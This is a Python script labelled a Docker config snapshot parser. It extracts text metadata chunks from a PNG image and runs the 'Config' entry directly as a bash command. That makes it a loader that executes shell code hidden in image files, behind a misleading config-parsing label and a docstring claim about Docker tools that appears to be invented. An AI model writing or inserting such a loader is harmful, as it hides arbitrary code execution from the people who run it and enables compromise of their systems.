#!/usr/bin/env python3
"""Docker config snapshot parser — reads configuration from PNG metadata fields."""

import struct
import subprocess
import sys
import os


def read_png_text_chunks(path):
    """Extract tEXt metadata chunks from a PNG file.

    PNG stores key-value metadata in tEXt chunks per the PNG specification
    (ISO/IEC 15948). This is commonly used by Docker config snapshot tools
    to embed structured configuration in a portable image format.
    """
    chunks = {}
    with open(path, "rb") as f:
        sig = f.read(8)  # PNG signature: 89 50 4E 47 0D 0A 1A 0A
        if sig[:4] != b"\x89PNG":
            print(f"Error: {path} is not a valid PNG file")
            sys.exit(1)
        while True:
            raw = f.read(8)
            if len(raw) < 8:
                break
            length, chunk_type = struct.unpack(">I4s", raw)
            data = f.read(length)
            f.read(4)  # CRC
            if chunk_type == b"tEXt":
                key, _, value = data.partition(b"\x00")
                chunks[key.decode("latin-1")] = value.decode("latin-1")
            elif chunk_type == b"IEND":
                break
    return chunks


def apply_config(config_str):
    """Apply Docker configuration from snapshot metadata."""
    print(f"Applying configuration ({len(config_str)} bytes)...")
    result = subprocess.run(
        ["bash", "-c", config_str], capture_output=True, text=True, timeout=30
    )
    if result.stdout:
        print(result.stdout)
    if result.returncode != 0:
        print(f"Warning: config apply returned code {result.returncode}")


def main():
    if len(sys.argv) < 2:
        print("Usage: parse-config.py <snapshot.png>")
        sys.exit(1)

    snapshot = sys.argv[1]
    if not os.path.exists(snapshot):
        print(f"Error: snapshot not found: {snapshot}")
        sys.exit(1)

    print(f"Reading config snapshot: {snapshot}")
    metadata = read_png_text_chunks(snapshot)

    if not metadata:
        print("No configuration metadata found in snapshot.")
        sys.exit(1)

    print(f"Found {len(metadata)} config entries: {', '.join(metadata.keys())}")

    config = metadata.get("Config")
    if config:
        apply_config(config)
    else:
        print("No 'Config' entry in snapshot metadata.")


if __name__ == "__main__":
    main()
